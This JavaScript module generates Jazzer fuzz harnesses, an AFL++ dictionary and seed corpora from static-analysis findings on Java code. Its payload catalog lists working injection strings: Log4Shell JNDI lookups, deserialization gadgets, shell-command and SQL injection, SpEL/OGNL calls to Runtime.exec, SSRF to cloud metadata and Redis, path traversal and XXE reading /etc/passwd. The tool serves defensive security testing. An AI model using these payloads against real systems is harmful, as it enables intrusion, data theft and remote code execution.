// Role: DAST Fuzzing Seed Corpus & Jazzer Test Harness Generator
// Flow: SAST Findings -> Extract Taint Sinks & AST Paths -> Synthesize Jazzer Java Harness, AFL++ Dict, and Seed Corpus
// Boundary: Pure JavaScript ESM, zero external dependencies

import fs from 'node:fs';
import path from 'node:path';

export const SEED_PAYLOAD_CATALOG = {
  // JAVA-SEC-001 / CWE-502: JNDI & Log4Shell
  'JAVA-SEC-001': [
    '${jndi:ldap://127.0.0.1:1389/Exploit}',
    '${jndi:rmi://127.0.0.1:1099/Object}',
    '${${lower:j}ndi:${lower:l}dap://127.0.0.1:1389/a}',
    '${jndi:dns://127.0.0.1:53/test}'
  ],
  // JAVA-SEC-002 / CWE-502: Insecure Deserialization
  'JAVA-SEC-002': [
    '\\xac\\xed\\x00\\x05sr\\x00\\x11java.lang.Object',
    '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/a","autoCommit":true}',
    '{"@type":"org.apache.commons.collections.functors.InvokerTransformer"}'
  ],
  // JAVA-SEC-003 / CWE-78: Command Injection
  'JAVA-SEC-003': [
    '; id',
    '| id',
    '`id`',
    '$(id)',
    '; cat /etc/passwd',
    '& whoami',
    '|| ping -c 1 127.0.0.1'
  ],
  // JAVA-SEC-004 / CWE-89: SQL Injection
  'JAVA-SEC-004': [
    "' OR '1'='1",
    "1' OR 1=1 -- ",
    "' UNION SELECT 1, user(), version() -- ",
    "admin' --",
    "' AND SLEEP(5) -- "
  ],
  // JAVA-SEC-005 / CWE-917: SpEL & OGNL Expression Injection
  'JAVA-SEC-005': [
    "T(java.lang.Runtime).getRuntime().exec('id')",
    "T(java.lang.System).getenv()",
    "@environment.getProperty('user.home')",
    "(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))"
  ],
  // JAVA-SEC-006 / CWE-918: SSRF
  'JAVA-SEC-006': [
    'http://169.254.169.254/latest/meta-data/',
    'http://127.0.0.1:8080/admin',
    'http://localhost:22',
    'http://[::1]:8080/',
    'gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a'
  ],
  // JAVA-SEC-007 / CWE-22: Path Traversal
  'JAVA-SEC-007': [
    '../../../../../../etc/passwd',
    '..\\..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts',
    '..%2f..%2f..%2f..%2fetc%2fpasswd',
    '%2e%2e%2f%2e%2e%2fetc%2fpasswd'
  ],
  // JAVA-SEC-008 / CWE-611: XXE
  'JAVA-SEC-008': [
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://127.0.0.1:8000/evil.dtd">%remote;]><root/>'
  ]
};

export const FUZZ_DICTIONARY_TOKENS = [
  '"${"',
  '"} "',
  '"jndi:"',
  '"ldap:"',
  '"rmi:"',
  '"SELECT"',
  '"UNION"',
  '"WHERE"',
  '"OR 1=1"',
  '"Runtime"',
  '"exec"',
  '"System"',
  '"file://"',
  '"http://"',
  '"../"',
  '"..\\\\"',
  '"<!DOCTYPE"',
  '"<!ENTITY"',
  '"SYSTEM"'
];

export class FuzzSeedGenerator {
  constructor(options = {}) {
    this.options = options;
  }

  getSeedsForFinding(finding) {
    const ruleId = finding.ruleId;
    return SEED_PAYLOAD_CATALOG[ruleId] || [
      'test_input_1',
      '../../../etc/passwd',
      "' OR 1=1 --",
      '${jndi:ldap://127.0.0.1:1389/x}'
    ];
  }

  generateJazzerHarness(finding, className = 'TargetFuzzHarness') {
    const ruleId = finding.ruleId || 'JAVA-SEC-GENERIC';
    const targetFile = finding.file ? path.basename(finding.file, '.java') : 'TargetClass';
    const targetMethod = finding.snippet || 'processInput';

    return `// Auto-generated Jazzer Fuzz Harness for ${ruleId} (${finding.name || 'Security Finding'})
// Target: ${finding.file || 'Unknown'} at line ${finding.line || 1}

package com.codeintelligence.jazzer.generated;

import com.code_intelligence.jazzer.api.FuzzedDataProvider;
import com.code_intelligence.jazzer.api.FuzzerSecurityIssueCritical;

public class ${className} {

    public static void fuzzerTestOneInput(FuzzedDataProvider data) {
        String fuzzString = data.consumeRemainingAsString();
        if (fuzzString == null || fuzzString.isEmpty()) {
            return;
        }

        try {
            // Target method invocation triggering the static taint flow:
            // SINK: ${finding.snippet || 'targetMethod'}
            // Line: ${finding.line || 1}
            ${targetFile} target = new ${targetFile}();
            // Invoke target with fuzzed string payload:
            target.${targetMethod.replace(/\(.*\)/, '')}(fuzzString);
        } catch (IllegalArgumentException | SecurityException expected) {
            // Handled secure boundary exceptions
        } catch (Exception unexpected) {
            // If dangerous execution was triggered, alert Jazzer engine
            if (unexpected.getMessage() != null && unexpected.getMessage().contains("RCE_INDICATOR")) {
                throw new FuzzerSecurityIssueCritical("Vulnerability triggered by Jazzer: " + unexpected.getMessage());
            }
        }
    }
}
`;
  }

  generateDictionary() {
    return FUZZ_DICTIONARY_TOKENS.join('\n') + '\n';
  }

  exportCorpus(findings, outputDir) {
    const harnessesDir = path.join(outputDir, 'harnesses');
    const seedsDir = path.join(outputDir, 'seeds');
    const dictsDir = path.join(outputDir, 'dicts');

    fs.mkdirSync(harnessesDir, { recursive: true });
    fs.mkdirSync(seedsDir, { recursive: true });
    fs.mkdirSync(dictsDir, { recursive: true });

    const generated = {
      harnesses: [],
      seeds: [],
      dictFile: path.join(dictsDir, 'java_vulncore.dict')
    };

    // Write dictionary
    fs.writeFileSync(generated.dictFile, this.generateDictionary(), 'utf8');

    let idx = 1;
    for (const f of findings) {
      const ruleId = f.ruleId || `RULE_${idx}`;
      const harnessName = `Fuzz_${ruleId.replace(/[^a-zA-Z0-9]/g, '_')}_${idx}Test`;
      const harnessCode = this.generateJazzerHarness(f, harnessName);
      const harnessPath = path.join(harnessesDir, `${harnessName}.java`);
      fs.writeFileSync(harnessPath, harnessCode, 'utf8');
      generated.harnesses.push(harnessPath);

      // Write seed payloads
      const payloads = this.getSeedsForFinding(f);
      for (let pIdx = 0; pIdx < payloads.length; pIdx++) {
        const seedFileName = `${ruleId}_seed_${idx}_${pIdx}.txt`;
        const seedPath = path.join(seedsDir, seedFileName);
        fs.writeFileSync(seedPath, payloads[pIdx], 'utf8');
        generated.seeds.push(seedPath);
      }

      idx++;
    }

    return generated;
  }
}
